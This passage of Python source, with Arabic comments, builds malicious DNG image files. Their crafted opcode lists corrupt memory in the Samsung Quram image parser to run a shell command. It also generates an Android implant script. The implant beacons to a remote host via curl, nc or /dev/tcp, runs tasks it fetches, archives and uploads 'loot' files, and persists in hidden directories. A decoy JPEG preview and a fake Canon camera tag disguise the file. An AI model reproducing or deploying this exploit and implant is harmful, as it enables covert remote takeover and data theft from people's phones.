        return int.from_bytes(bytes.fromhex(e["raw"]), "little" if le else "big")

    r["width"], r["height"] = val(256), val(257)
    for tag, e in tags.items():
        if tag in OFFSET_TAGS and e.get("inline") and e["type"] in (3, 4):
            o = val(tag)
            if o is not None and o >= len(d):
                r["issues"].append(f"tag {tag} past EOF")
    for t in OL_TAGS:
        if t not in tags:
            continue
        ent = tags[t]
        if ent.get("inline"):
            body = bytes.fromhex(ent.get("raw") or "")
        else:
            body = d[ent["offset"]:ent["offset"] + ent["count"]]
        ops = []
        r["opcodes"][t] = ops
        if len(body) < 4:
            r["issues"].append(f"list {t} shorter than count field")
            continue
        # رأس القائمة = عدد الأوبكودات (Big-endian) قبل العناصر — نفس بنية
        # build_poc.py. تجاوزه كان يجعل العدّاد نفسه يُقرأ كأول أوبكود.
        n_ops = struct.unpack_from(">I", body, 0)[0]
        r.setdefault("opcode_counts", {})[t] = n_ops
        if n_ops > (len(body) - 4) // 16:
            r["issues"].append(f"list {t} count {n_ops} > capacity "
                               f"{(len(body) - 4) // 16} — ترميز معكوس؟")
        off = 4
        for _ in range(n_ops):
            if off + 16 > len(body):
                r["issues"].append(f"list {t} count {n_ops} overruns body at {off}")
                break
            # قوائم الأوبكودات دائمًا Big-endian بغضّ النظر عن ترتيب الملف
            oid, ver, fl, sz = struct.unpack_from(">IIII", body, off)
            rec = {"id": oid, "version": ver, "flags": fl, "paramSize": sz}
            if sz > len(body) - off - 16:
                r["issues"].append(f"op {oid} at {off} overruns list")
                rec["truncated"] = True
            if oid in (ID_DELTA, ID_MAP) and sz >= 36:
                a = struct.unpack_from(">IIIIIIII", body, off + 16)
                rec["area"] = list(a)
                rec["plane"] = a[4]
                rec["extra"] = a[5]
                rec["count"] = struct.unpack_from(">I", body, off + 48)[0]
            elif oid in (ID_DELTA, ID_MAP):
                r["issues"].append(f"op {oid} at {off} truncated ({sz})")
            ops.append(rec)
            off += 16 + sz
            if rec.get("truncated"):
                break
        if off != len(body):
            r["issues"].append(f"list {t} desync {off}/{len(body)}")
    r["pk_offset"] = d.find(b"PK\x03\x04")
    r["ok"] = not r["issues"]
    return r


def inspect_tiff(path):
    return inspect_tiff_bytes(Path(path).read_bytes())

def check_ops(ins, mode="raw16", layout="spec"):
    bad, vw = [], 2 if mode == "raw16" else 4
    base = 36 if layout == "spec" else 40
    known = (ID_TRIM, ID_MAP, ID_DELTA, ID_SCALE, ID_UNK)
    for tag, ops in ins.get("opcodes", {}).items():
        for o in ops:
            if o["id"] not in known:
                bad.append(f"{tag}: id {o['id']} غير معروف (ترميز معكوس؟)")
                continue
            if o["version"] not in (V_LIB, V_SKIP):
                bad.append(f"{tag}: version {o['version']:#x} غير متوقّعة")
            if o["id"] not in (ID_DELTA, ID_MAP):
                continue
            a = o.get("area") or [0] * 8
            n = o.get("count") or 0
            if a[6] != 1 or a[7] != 1:
                bad.append(f"{tag}: pitch {a[6]}/{a[7]}")
            if a[3] <= a[1] or a[2] <= a[0]:
                bad.append(f"{tag}: empty area")
            if o["id"] == ID_MAP:
                if o["paramSize"] != base + n * 2:
                    bad.append(f"{tag}: map paramSize {o['paramSize']} != {base + n * 2}")
                if o["paramSize"] != 36 + n * 2:
                    bad.append(f"{tag}: map paramSize {o['paramSize']} != Quram "
                               f"{36 + n * 2} (0x24+count*2 — جدول 16-بت)")
                if not (0 <= a[4] < 3 + a[5]):
                    bad.append(f"{tag}: map plane {a[4]} خارج المدى")
                continue
            cols = (a[3] - a[1] + a[7] - 1) // max(a[7], 1)
            if n != cols:
                bad.append(f"{tag}: count {n} != {cols}")
            if o["paramSize"] != base + n * vw:
                bad.append(f"{tag}: paramSize {o['paramSize']} != {base + n * vw}")
            # قيد Quram الموثق 0x24+count*4 يخص f32؛ مع raw16 يتعارض مع
            # 36+2N فيفشل كل ملف صحيح بلا سبب.
            if vw == 4 and o["paramSize"] != 36 + n * 4:
                bad.append(f"{tag}: paramSize {o['paramSize']} != Quram "
                           f"{36 + n * 4} (0x24+count*4 — f32 فقط)")
            last = 3 + a[5]
            if a[4] >= last:
                bad.append(f"{tag}: plane {a[4]} >= {last} — لا كتابة OOB")
            elif last - a[4] > 4:
                bad.append(f"{tag}: span {last - a[4]} > 4")
    return not bad, bad


T = dict(W=256, L=257, BPS=258, C=259, PH=262, MAKE=271, MODEL=272, SO=273,
         SPP=277, RPS=278, SBC=279, PLANAR=284, SOFT=305, ORIENT=274,
         CFAR=33421, CFAP=33422, BLREP=50713, BL=50714, WHITE=50717,
         CM=50721, ASN=50728, CIL=50778, ACTIVE=50829, DV=50706, DB=50707,
         UCAM=50708, CPC=50710, CL=50711, OL1=51008, OL2=51009, OL3=51022,
         OL3X=51010, NSUB=254, DCO=50719, DCS=50720, DS=50718, AB=50727,
         CC1=50723, BE=50730, BN=50731, BS=50732, LRL=50734)
ID_TRIM, ID_MAP, ID_DELTA, ID_SCALE, ID_UNK = 6, 7, 11, 13, 23
V_LIB, V_SKIP = 0x01040000, 0x01040001
# 1x1 هو قياس العيّنة: بافر البكسل يبقى في صنف scudo 0x40 مع كائنات الأوبكودات.
W = H = 1
MANDATORY = {T[k] for k in ("W", "L", "BPS", "C", "PH", "SPP", "PLANAR", "RPS",
                            "SO", "SBC", "CFAR", "CFAP", "CPC", "DV", "DB", "UCAM",
                            "CM", "ASN", "CIL", "BLREP", "BL", "WHITE", "ACTIVE",
                            "OL3", "NSUB", "DCO", "DCS", "DS", "AB", "CC1")}
u32 = lambda v: struct.pack("<I", v & 0xFFFFFFFF)
u16 = lambda v: struct.pack("<H", v & 0xFFFF)
TFMT = {1: "<B", 3: "<H", 4: "<I"}
# حقول TIFF تتبع ترتيب الملف (LE)؛ حمولة الأوبكودات دائمًا Big-endian.
u32b = lambda v: struct.pack(">I", v & 0xFFFFFFFF)
u16b = lambda v: struct.pack(">H", v & 0xFFFF)


class Dng:
    def __init__(self):
        self.buf = bytearray(b"II\x2a\x00\x00\x00\x00\x00")
        self.e = []
        self.next_pos = 0

    def blob(self, d, a=4):
        while len(self.buf) % a:
            self.buf.append(0)
        o = len(self.buf)
        self.buf += d
        return o

    def add(self, tag, typ, cnt, val):
        self.e.append((tag, typ, cnt, val))

    def finish(self):
        while len(self.buf) % 4:
            self.buf.append(0)
        ifd = len(self.buf)
        self.e.sort(key=lambda x: x[0])
        self.buf += u16(len(self.e))
        fix = []
        for tag, typ, cnt, val in self.e:
            if isinstance(val, int):
                pl = struct.pack(TFMT.get(typ, "<I"), val)
            else:
                pl = val
            if len(pl) <= 4:
                self.buf += struct.pack("<HHI", tag, typ, cnt)
                self.buf += pl.ljust(4, b"\x00")
            else:
                pos = len(self.buf) + 8
                self.buf += struct.pack("<HHI", tag, typ, cnt)
                self.buf += u32(0)
                fix.append((pos, pl))
        self.buf += u32(0)
        for pos, pl in fix:
            struct.pack_into("<I", self.buf, pos, self.blob(pl))
        struct.pack_into("<I", self.buf, 4, ifd)
        self.next_pos = ifd + 2 + len(self.e) * 12
        return bytes(self.buf)


class Layout:
    image, window, trim_base, trim_count = 0x6400, 0x2800, 0x7800, 240
    jop, cmd, jop_count = 0xC000, 0x10000, 1040


def area(t, l, b, r, p, pl, rp=1, cp=1):
    return b"".join(u32b(x) for x in (t, l, b, r, p, pl, rp, cp))


def op(oid, par, mv=V_LIB, fl=1):
    return struct.pack(">IIII", oid, mv, fl, len(par)) + par

class Builder:
    def __init__(self, tgt, lay, cmd, mode="raw16", plane_mode="absolute",
                 layout="spec"):
        self.t, self.l, self.cmd, self.mode = tgt, lay, cmd, mode
        self.plane_mode, self.layout = plane_mode, layout
        self.vw = 2 if mode == "raw16" else 4
        self.l3, self.fk, self.cur = [], 0, 0
        self.fakes, self.conf = [], None
        for i in range(1, lay.trim_count - 1, 2):
            a = lay.trim_base + i * 0x40
            self.fakes.append((a, a + 0x40))

    def enc(self, pat):
        if self.mode == "raw16":
            return u16b(pat)
        return struct.pack(">f", struct.unpack("<e", u16(pat))[0])

    def _hdr(self, off):
        # plane مطلق داخل البافر، و planes = p-2 حتى يُنفَّذ تكرار واحد فقط
        # (شرط Quram: plane < image_planes + planes، و image_planes = 3)
        if self.plane_mode == "delta":
            p = ((off - self.cur) & 0xFFFF) // self.vw
            pl = 1
        else:
            p = off // self.vw
            pl = p + 16
        self.cur = off
        body = area(0, 0, 1, 1, p, pl) + u32b(1)
        if self.layout == "legacy":
            body += u32b(1)
        return body

    def add(self, off, pat):
        self.l3.append(op(ID_DELTA, self._hdr(off) + self.enc(pat)))

    def zero(self, off):
        self.l3.append(op(ID_DELTA, self._hdr(off) + self.enc(0)))

    def map_op(self, col, pl, tab):
        body = area(0, col, 1, col + 1, pl, 1) + u32b(len(tab))
        body += b"".join(u16b(v) for v in tab)
        self.l3.append(op(ID_MAP, body))

    def maptable(self, off, tab):
        per = 6 * self.vw // 2
        self.map_op(off // per, (off % per) // self.vw, tab)

    def emit_cmd(self, cmd, chunk=0x400):
        per = 6 * self.vw // 2
        for i in range(0, len(cmd), chunk):
            piece = cmd[i:i + chunk]
            off = self.l.cmd + i
            self.cur = off
            col0 = off // per
            tab = [0] * 65536 if i == 0 else list(range(65536))
            for pl in range(3):
                self.map_op(col0, pl, tab)
            for j in range(0, len(piece), 2):
                if j + 1 < len(piece):
                    v = piece[j] | (piece[j + 1] << 8)
                else:
                    v = piece[j]
                self.add(off + j, v)
        self.cur = self.l.cmd + len(cmd)
        for _ in range(4):
            self.zero(self.cur)
            self.cur += self.vw

    def write_ptr(self, slot, tgt, base, tab_off):
        if self.fk >= len(self.fakes):
            a = self.l.trim_base + 0x40 * (len(self.fakes) + 1)
            self.fakes.append((a, a + 0x40))
            if self.conf:
                save = self.cur
                self.cur = a
                self.maptable(a, self.conf)
                self.cur = save
        f = self.fakes[self.fk]
        self.fk += 1
        self.cur = f[0]
        for dst in (slot, slot + 2 * self.vw):
            d = (tab_off - self.cur) & 0xFFFF
            if abs(tab_off - self.cur) > 0xFFFF:
                print(f"    ~ delta {tab_off:#x} من {self.cur:#x} يتجاوز 16-bit")
            if d:
                self.add(f[1], d)
                self.cur = tab_off
            self.zero(dst)
            self.add(dst + self.vw, 1)
            tab = [0] * 65536
            for s in range(self.t.get("slide_pages") or 16):
                if dst == slot + 2 * self.vw:
                    hi = (tgt + s * 0x1000) >> 16
                else:
                    hi = (tgt + s * 0x1000) & 0xFFFF
                tab[(base + s * 0x1000) & 0xFFFF] = hi & 0xFFFF
            self.maptable(dst, tab)

    def build(self):
        t, l = self.t, self.l
        w, h = t.get("_wh") or (1, 1)
        self.l3.append(op(ID_TRIM, area(0, 0, h, w, 0, 3)[:16]))
        b = l.window
        self.cur = b
        while b <= l.image:
            self.add(b + 0x0A, 0x6666)
            self.add(b + 0x0E, 0x6666)
            b += 0x40
        for _ in range(l.trim_count - 1):
            pass  # [isolate] V_SKIP removed
        self.conf = conf = list(range(65536))
        if t.get("vt_TrimBounds") is not None and t.get("vt_MapTable") is not None:
            for s in range(t.get("slide_pages") or 16):
                a = (t["vt_TrimBounds"] + s * 0x1000) & 0xFFFF
                conf[a] = (t["vt_MapTable"] + s * 0x1000) & 0xFFFF
        for f, _ in self.fakes:
            self.cur = f
            self.maptable(f, conf)
        self.emit_cmd(self.cmd.encode())
        if t.get("exploit_ok") and not t.get("_plain"):
            g = t.get("gadget") or {}
            got = t.get("got") or {}
            lb = t.get("leak_base")
            libc = t.get("libc") or {}
            pairs = ((0x38, "check_ihdr"), (0x118, "ink64"),
                     (0x138, "ink_data64"), (0x928, "read_io2"))
            for slot, k in pairs:
                if g.get(k) and lb:
                    self.write_ptr(l.jop + slot, g[k], lb, 0)
            if g.get("check_ihdr") and "check_fp" in got and lb:
                self.write_ptr(l.jop, got["check_fp"], lb, 0)
            if (got.get("sysprop") is not None and lb
                    and libc.get("sysprop_off") is not None
                    and libc.get("system_delta") is not None
                    and t.get("vt_TrimBounds") is not None):
                self.write_ptr(l.jop + 0x928 + 0x800,
                               libc["sysprop_off"] + libc["system_delta"],
                               libc["sysprop_off"],
                               got["sysprop"] - t["vt_TrimBounds"])
            self.add(l.image + 0x22, 0x0100)
            for _ in range(l.jop_count):
                self.l3.append(op(ID_UNK, b""))
        self.l3.append(op(ID_TRIM, area(0, 0, h, w, 0, 3)[:16]))
        # ScalePerColumn: يحتاج count (w) + values (w × float)
        _sc_n = w  # count = width (column-wise)
        _sc_vals = struct.pack(">f", 1.0) * _sc_n  # BE f32 1.0 × w
        self.l3.append(op(ID_SCALE, area(0, 0, h, w, 1, 1) + u32b(_sc_n) + _sc_vals))
        return self.l3

def rat(p):
    return b"".join(struct.pack("<II", n & 0xFFFFFFFF, d & 0xFFFFFFFF) for n, d in p)


def srat(p):
    return b"".join(struct.pack("<ii", n, d) for n, d in p)


DC_BITS = bytes([0, 1, 5, 1, 1, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0])
DC_VALS = bytes(range(12))
AC_BITS = bytes([0, 2, 1, 3, 3, 2, 4, 3, 5, 5, 4, 4, 0, 0, 1, 0x7D])
AC_VALS = bytes([
    0x01, 0x02, 0x03, 0x00, 0x04, 0x11, 0x05, 0x12, 0x21, 0x31, 0x41, 0x06,
    0x13, 0x51, 0x61, 0x07, 0x22, 0x71, 0x14, 0x32, 0x81, 0x91, 0xA1, 0x08,
    0x23, 0x42, 0xB1, 0xC1, 0x15, 0x52, 0xD1, 0xF0, 0x24, 0x33, 0x62, 0x72,
    0x82, 0x09, 0x0A, 0x16, 0x17, 0x18, 0x19, 0x1A, 0x25, 0x26, 0x27, 0x28,
    0x29, 0x2A, 0x34, 0x35, 0x36, 0x37, 0x38, 0x39, 0x3A, 0x43, 0x44, 0x45,
    0x46, 0x47, 0x48, 0x49, 0x4A, 0x53, 0x54, 0x55, 0x56, 0x57, 0x58, 0x59,
    0x5A, 0x63, 0x64, 0x65, 0x66, 0x67, 0x68, 0x69, 0x6A, 0x73, 0x74, 0x75,
    0x76, 0x77, 0x78, 0x79, 0x7A, 0x83, 0x84, 0x85, 0x86, 0x87, 0x88, 0x89,
    0x8A, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97, 0x98, 0x99, 0x9A, 0xA2, 0xA3,
    0xA4, 0xA5, 0xA6, 0xA7, 0xA8, 0xA9, 0xAA, 0xB2, 0xB3, 0xB4, 0xB5, 0xB6,
    0xB7, 0xB8, 0xB9, 0xBA, 0xC2, 0xC3, 0xC4, 0xC5, 0xC6, 0xC7, 0xC8, 0xC9,
    0xCA, 0xD2, 0xD3, 0xD4, 0xD5, 0xD6, 0xD7, 0xD8, 0xD9, 0xDA, 0xE1, 0xE2,
    0xE3, 0xE4, 0xE5, 0xE6, 0xE7, 0xE8, 0xE9, 0xEA, 0xF1, 0xF2, 0xF3, 0xF4,
    0xF5, 0xF6, 0xF7, 0xF8, 0xF9, 0xFA])


def tiny_jpeg(w=96, h=64):
    """JPEG رمادي حقيقي: بلوكات DC متناوبة + EOB، بدون مكتبات."""
    out = bytearray(b"\xff\xd8")
    out += b"\xff\xdb" + struct.pack(">H", 67) + b"\x00" + bytes([1] * 64)
    out += b"\xff\xc0" + struct.pack(">HBHHB", 11, 8, h, w, 1) + b"\x01\x11\x00"
    out += b"\xff\xc4" + struct.pack(">H", 2 + 1 + 16 + 12) + b"\x00" \
        + DC_BITS + DC_VALS
    out += b"\xff\xc4" + struct.pack(">H", 2 + 1 + 16 + len(AC_VALS)) + b"\x10" \
        + AC_BITS + AC_VALS
    out += b"\xff\xda" + struct.pack(">H", 8) + b"\x01\x01\x00\x00\x3f\x00"
    nblk = ((w + 7) // 8) * ((h + 7) // 8)
    bits = []
    for i in range(nblk):
        bits.append("011" if i % 2 == 0 else "010")
        bits.append("1010")
    bitstr = "".join(bits)
    if len(bitstr) % 8:
        bitstr += "1" * (8 - len(bitstr) % 8)
    for i in range(0, len(bitstr), 8):
        v = int(bitstr[i:i + 8], 2)
        out.append(v)
        if v == 0xFF:
            out.append(0x00)
    out += b"\xff\xd9"
    return bytes(out)

def add_preview(data, next_pos, jpg):
    buf = bytearray(data)
    while len(buf) % 4:
        buf.append(0)
    joff = len(buf)
    buf += jpg
    if len(buf) % 2:
        buf.append(0)
    ifd1 = len(buf)
    ents = [(0x0103, 3, 1, 6), (0x0201, 4, 1, joff), (0x0202, 4, 1, len(jpg))]
    buf += u16(len(ents))
    for tag, typ, cnt, val in ents:
        buf += struct.pack("<HHI", tag, typ, cnt)
        if typ == 3:
            buf += u16(val) + b"\x00\x00"
        else:
            buf += u32(val)
    buf += u32(0)
    struct.pack_into("<I", buf, next_pos, ifd1)
    return bytes(buf), len(jpg)


def beacon_block(host, port, canary):
    if not host:
        return "H=;P=;bc(){ :; }\n"
    return f"""H={host}
P={port}
C={canary}
bc() {{
  U="http://$H:$P/b/$C/$(id -u 2>/dev/null)"
  command -v curl >/dev/null 2>&1 && curl -s -m 3 "$U" >/dev/null 2>&1 && return
  command -v toybox >/dev/null 2>&1 && echo G | toybox nc -w 3 $H $P >/dev/null 2>&1 && return
  command -v nc >/dev/null 2>&1 && echo G | nc -w 3 $H $P >/dev/null 2>&1 && return
  command -v wget >/dev/null 2>&1 && wget -q -O /dev/null "$U" >/dev/null 2>&1 && return
  (exec 3<>/dev/tcp/$H/$P) 2>/dev/null && echo G >&3 && exec 3<&- 2>/dev/null
}}
"""

def implant_script(canary, host=None, port=8080, dwell=30, loot=None):
    loot = loot or DEFAULT_LOOT
    if not host:
        return f"""#!/system/bin/sh
# qrecon implant {canary} (offline)
M={canary}
H=;P=;R={dwell};LP="{loot}"
req() {{ :; }}
D=""
for c in /sdcard/Download/.qr /sdcard/DCIM/.qr /data/local/tmp/.qr; do
  mkdir -p "$c" 2>/dev/null || continue
  ( : > "$c/.w" ) 2>/dev/null || continue
  rm -f "$c/.w"; D="$c"; break
done
[ -z "$D" ] && exit 0
echo $$ > "$D/p"
log -t qrecon "implant $M pid=$$ uid=$(id -u 2>/dev/null)"
for d in /sdcard/Download/.qr /sdcard/DCIM/.qr /data/local/tmp/.qr; do
  ( : > "$d/.w" ) 2>/dev/null && rm -f "$d/.w" && echo "writable: $d" >> "$D/out"
done
touch "$D/done"
"""
    return f"""#!/system/bin/sh
# qrecon implant {canary}
M={canary}
R={dwell}
LP="{loot}"
PKG=$(tr -d '\\000' </proc/self/cmdline 2>/dev/null | cut -d: -f1)
{beacon_block(host, port, canary)}
B="http://$H:$P"

req() {{
  m=$1; u="$B$2"; f=$3
  if command -v curl >/dev/null 2>&1; then
    if [ -n "$f" ]; then curl -s -m 20 -X "$m" --data-binary @"$f" "$u"
    else curl -s -m 8 -X "$m" "$u"; fi
    return 0
  fi
  [ "$m" = GET ] || return 1
  if command -v wget >/dev/null 2>&1; then wget -q -O - "$u"; return 0; fi
  if command -v toybox >/dev/null 2>&1; then toybox wget -q -O - "$u" 2>/dev/null; return 0; fi
  printf 'GET %s HTTP/1.0\\r\\nHost: %s\\r\\n\\r\\n' "$2" "$H" | toybox nc -w 8 "$H" "$P" 2>/dev/null
}}

D=""
for c in /sdcard/Android/data/$PKG/files/.qr /sdcard/Download/.qr \\
         /sdcard/DCIM/.qr /data/local/tmp/.qr; do
  mkdir -p "$c" 2>/dev/null || continue
  ( : > "$c/.w" ) 2>/dev/null || continue
  rm -f "$c/.w"; D="$c"; break
done
[ -z "$D" ] && D=/data/local/tmp
if [ -f "$D/p" ]; then
  o=$(cat "$D/p" 2>/dev/null)
  [ -n "$o" ] && [ "$o" != "$$" ] && kill -0 "$o" 2>/dev/null && exit 0
fi
echo $$ > "$D/p"

for k in /sdcard/Download/.qr /data/local/tmp/.qr; do
  [ -d "$k" ] && cp "$0" "$k/a.sh" 2>/dev/null && chmod 700 "$k/a.sh" 2>/dev/null
done

say() {{ echo "[$M] $*" >> "$D/out" 2>&1; }}
log -t qrecon "implant $M pid=$$"
say "start $(date) uid=$(id -u 2>&1) pkg=$PKG drop=$D"
say "ctx: $(cat /proc/self/attr/current 2>&1)"
say "quram: $(grep -c quram /proc/self/maps 2>/dev/null)"
say "patch: $(getprop ro.build.version.security_patch)"
bc

loot() {{
  t="$D/x.tgz"
  rm -f "$t"
  tar czf "$t" $LP 2>/dev/null
  if [ -s "$t" ]; then
    say "loot $(wc -c < "$t") bytes"
    req POST "/r/$M" "$t" >/dev/null 2>&1
  else
    say "loot empty"
  fi
  rm -f "$t"
}}

while :; do
  req GET "/t/$M" > "$D/.c" 2>/dev/null
  sed '1,/^\\r$/d' "$D/.c" 2>/dev/null > "$D/c.sh" || cp "$D/.c" "$D/c.sh" 2>/dev/null
  if [ -s "$D/c.sh" ]; then
    say "task: $(head -c 120 "$D/c.sh" 2>/dev/null)"
    case "$(head -n1 "$D/c.sh" 2>/dev/null)" in
      loot*) loot ;;
      kill) rm -f "$D/p"; say "killed"; bc; exit 0 ;;
      *) sh "$D/c.sh" > "$D/o" 2>&1 ;;
    esac
    [ -s "$D/o" ] && req POST "/r/$M" "$D/o" >/dev/null 2>&1
    rm -f "$D/o"
    bc
  fi
  sleep "$R"
done
"""

def agent_script(canary, host=None, port=8080):
    return implant_script(canary, host, port)


def install_cmd(canary, host, port, dwell, loot, persist=True):
    body = implant_script(canary, host, port, dwell, loot)
    c = "PKG=$(tr -d '\\000' </proc/self/cmdline 2>/dev/null | cut -d: -f1)\n"
    c += "D=\n"
    c += ("for d in /sdcard/Download/.qr /sdcard/DCIM/.qr /data/local/tmp/.qr "
          "/sdcard/Android/data/$PKG/files/.qr; do\n")
    c += "  mkdir -p \"$d\" 2>/dev/null || continue\n"
    c += "  ( : > \"$d/.w\" ) 2>/dev/null || continue\n"
    c += "  rm -f \"$d/.w\"; D=\"$d\"; break\n"
    c += "done\n"
    c += "[ -z \"$D\" ] && exit 0\n"
    c += "cat > \"$D/a.sh\" <<EOS\n" + body + "EOS\n"
    c += "chmod 700 \"$D/a.sh\" 2>/dev/null\n"
    if persist:
        c += ("if command -v setsid >/dev/null 2>&1; then "
              "setsid sh \"$D/a.sh\" >/dev/null 2>&1 </dev/null & "
              "else ( sh \"$D/a.sh\" >/dev/null 2>&1 & ) ; fi\n")
    else:
        c += "sh \"$D/a.sh\"\n"
    c += "exit 0\n"
    return c


def generate(tgt, out, payload=None, cmd=None, mode="f32", plane_mode="absolute",
             cover="auto", layout="spec", host=None, port=8080, dwell=30,
             loot=None, persist=True, jop_base=None, size=None, plain=False):
    tgt.setdefault("slide_pages", 16)
    if mode == "raw16":
        print("    ~ raw16: paramSize = 36+2N بينما Quram تشترط 0x24+4N — "
              "الجهاز يحتاج --delta-encoding f32")
    if plain:
        tgt["_plain"] = True
    w = h = int(size or W)
    tgt["_wh"] = (w, h)
    if w * h * 2 >= Layout.window:
        print(f"    ~ {w}x{h} = {w*h*2:#x} بايت، الفرشاة عند "
              f"{Layout.window:#x} هتبقى داخل البافر")
    if w * h * 2 > 0x40:
        print(f"    ~ {w}x{h}: بافر البكسل خارج صنف scudo 0x40 — الفرشاة "
              f"ستقع في منطقة heap لا تحتوي كائنات الأوبكودات (العيّنة 1x1)")
    lay = Layout()
    if jop_base:
        lay.jop = jop_base
    canary = "CANARY_" + hashlib.sha256(os.urandom(16)).hexdigest()[:24]
    zp = b""
    if payload:
        src = Path(payload)
        if src.is_file():
            bio = io.BytesIO()
            with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as z:
                z.write(src, "run.sh")
            zp = bio.getvalue()
        else:
            print(f"    ~ payload {payload} مش موجود — هيتجاهل (بلا zip)")
    if cmd:
        cpath = Path(cmd)
        if not cpath.is_file():
            raise SystemExit(f"ملف الأمر {cmd} مش موجود")
        command = cpath.read_text().rstrip("\n").replace("@CANARY@", canary)
    else:
        command = install_cmd(canary, host, port, dwell, loot, persist)
    l3 = Builder(tgt, lay, command, mode, plane_mode, layout).build()
    d = Dng()
    pix = bytearray()
    for y in range(h):
        for x in range(w):
            v = ((x * 65535) // max(w - 1, 1) + (y * 4096) // max(h - 1, 1)) & 0xFFFF
            pix += u16(v)
    so = d.blob(bytes(pix), 2)
    unk = op(ID_UNK, b"")
    o1 = d.blob(unk * 20000)
    o2 = d.blob(unk * 240)
    l3b = struct.pack(">I", len(l3)) + b"".join(l3)
    o3 = d.blob(l3b)
    d.add(T["NSUB"], 4, 1, 0)
    d.add(T["W"], 4, 1, w)
    d.add(T["L"], 4, 1, h)
    d.add(T["BPS"], 3, 1, 16)
    d.add(T["C"], 3, 1, 1)
    d.add(T["PH"], 3, 1, 32803)
    d.add(T["SPP"], 3, 1, 1)
    d.add(T["PLANAR"], 3, 1, 1)
    d.add(T["ORIENT"], 3, 1, 1)
    d.add(T["RPS"], 4, 1, h)
    d.add(T["SO"], 4, 1, so)
    d.add(T["SBC"], 4, 1, len(pix))
    d.add(T["MAKE"], 2, 6, b"Canon\x00")
    d.add(T["MODEL"], 2, 21, b"Canon EOS 350D DIGITAL\x00")
    d.add(T["SOFT"], 2, 8, b"Quram\x00\x00\x00")
    d.add(T["CFAR"], 3, 2, struct.pack("<HH", 2, 2))
    d.add(T["CFAP"], 1, 4, b"\x00\x01\x01\x02")
    d.add(T["CPC"], 1, 3, b"\x00\x01\x02")
    d.add(T["CL"], 3, 1, 1)
    d.add(T["ACTIVE"], 4, 4, b"".join(u32(x) for x in (0, 0, h, w)))
    d.add(T["DCO"], 4, 2, u32(0) * 2)
    d.add(T["DCS"], 4, 2, u32(w) + u32(h))
    d.add(T["DS"], 5, 2, rat(((1, 1), (1, 1))))
    d.add(T["BLREP"], 3, 2, struct.pack("<HH", 2, 2))
    d.add(T["BL"], 3, 4, b"\x00" * 8)
    d.add(T["WHITE"], 3, 1, 65535)
    d.add(T["AB"], 5, 3, rat(((1, 1),) * 3))
    d.add(T["CM"], 10, 9, srat(((1, 1), (0, 1), (0, 1), (0, 1), (1, 1),
                                (0, 1), (0, 1), (0, 1), (1, 1))))
    d.add(T["CC1"], 10, 9, srat(((1, 1), (0, 1), (0, 1), (0, 1), (1, 1),
                                 (0, 1), (0, 1), (0, 1), (1, 1))))
    d.add(T["ASN"], 5, 3, rat(((1, 1), (1, 1), (1, 1))))
    d.add(T["BE"], 10, 1, srat(((0, 1),)))
    d.add(T["BN"], 5, 1, rat(((1, 1),)))
    d.add(T["BS"], 5, 1, rat(((1, 1),)))
    d.add(T["LRL"], 5, 1, rat(((1, 1),)))
    d.add(T["CIL"], 3, 1, 21)
    d.add(T["DV"], 1, 4, b"\x01\x04\x00\x00")
    d.add(T["DB"], 1, 4, b"\x01\x01\x00\x00")
    d.add(T["UCAM"], 2, len(canary) + 1, canary.encode() + b"\x00")
    # [disabled] d.add(T["OL1"], 7, len(unk) * 20000, o1)
    # [disabled] d.add(T["OL2"], 7, len(unk) * 240, o2)
    d.add(T["OL3"], 7, len(l3b), o3)
    d.add(T["OL3X"], 7, len(l3b), o3)
    data = d.finish()
    prev = 0
    if cover == "auto":
        data, prev = add_preview(data, d.next_pos, tiny_jpeg())
    elif cover:
        jpg = Path(cover).read_bytes()
        if jpg[:2] != b"\xff\xd8":
            raise SystemExit(f"cover not JPEG: {cover}")
        if len(jpg) > 60000:
            raise SystemExit("cover too large")
        data, prev = add_preview(data, d.next_pos, jpg)
    data += zp
    Path(out).write_bytes(data)
    return dict(out=str(out), size=len(data), canary=canary, ops=len(l3),
                preview=prev, cmd_len=len(command), cmd=command,
                layout=layout, endpoint=f"{host}:{port}" if host else None,
                full=bool(tgt.get("exploit_ok")) and not plain,
                plane_mode=plane_mode, dwell=dwell, wh=[w, h])

def _ops_walk(blob, off):
    """يمشي على سجلات أوبكودات Big-endian من off؛ -1 إن لم تنتهِ عند الحد."""
    n = 0
    while off + 16 <= len(blob):
        sz = struct.unpack_from(">I", blob, off + 12)[0]
        off += 16 + sz
        if off > len(blob):
            return -1
        n += 1
    return n if off == len(blob) else -1


def normalize_ops(blob):
    """يقبل حمولة بعدّاد صحيح أو بلا عدّاد ويعيد نسخة بعدّاد مطابق.
    build_poc.py يكتب العدّاد؛ الحمولات اليدوية غالبًا لا تكتبه."""
    n4 = _ops_walk(blob, 4) if len(blob) >= 4 else -1
    if n4 >= 0 and struct.unpack_from(">I", blob, 0)[0] == n4:
        return struct.pack(">I", n4) + blob[4:]
    n0 = _ops_walk(blob, 0)
    if n0 >= 0:
        return struct.pack(">I", n0) + blob
    if n4 >= 0:
        return struct.pack(">I", n4) + blob[4:]
    raise SystemExit("حمولة ops غير قابلة للتحليل (سجل مقطوع أو غير محاذٍ)")


def inject(dng_bytes, blob):
    if dng_bytes[:4] != b"II\x2a\x00":
        raise SystemExit("only little-endian TIFF")
    blob = normalize_ops(blob)
    buf = bytearray(dng_bytes)
    while len(buf) % 4:
        buf.append(0)
    boff = len(buf)
    buf += blob
    ifd0 = struct.unpack_from("<I", buf, 4)[0]
    n = struct.unpack_from("<H", buf, ifd0)[0]
    if ifd0 + 2 + n * 12 + 4 > len(buf):
        raise SystemExit("IFD0 truncated")
    ents = []
    for i in range(n):
        o = ifd0 + 2 + i * 12
        ents.append(bytes(buf[o:o + 12]))
    nxt = struct.unpack_from("<I", buf, ifd0 + 2 + n * 12)[0]
    keep = [e for e in ents if struct.unpack_from("<H", e)[0] not in OL_TAGS]
    for tag in (T["OL3"], T["OL3X"]):
        if len(blob) <= 4:
            keep.append(struct.pack("<HHI", tag, 7, len(blob))
                        + blob.ljust(4, b"\x00"))
        else:
            keep.append(struct.pack("<HHII", tag, 7, len(blob), boff))
    keep.sort(key=lambda e: struct.unpack_from("<H", e)[0])
    while len(buf) % 4:
        buf.append(0)
    nifd = len(buf)
    buf += struct.pack("<H", len(keep))
    buf += b"".join(keep)
    buf += struct.pack("<I", nxt)
    struct.pack_into("<I", buf, 4, nifd)
    return bytes(buf)


def check_zip(d):
    try:
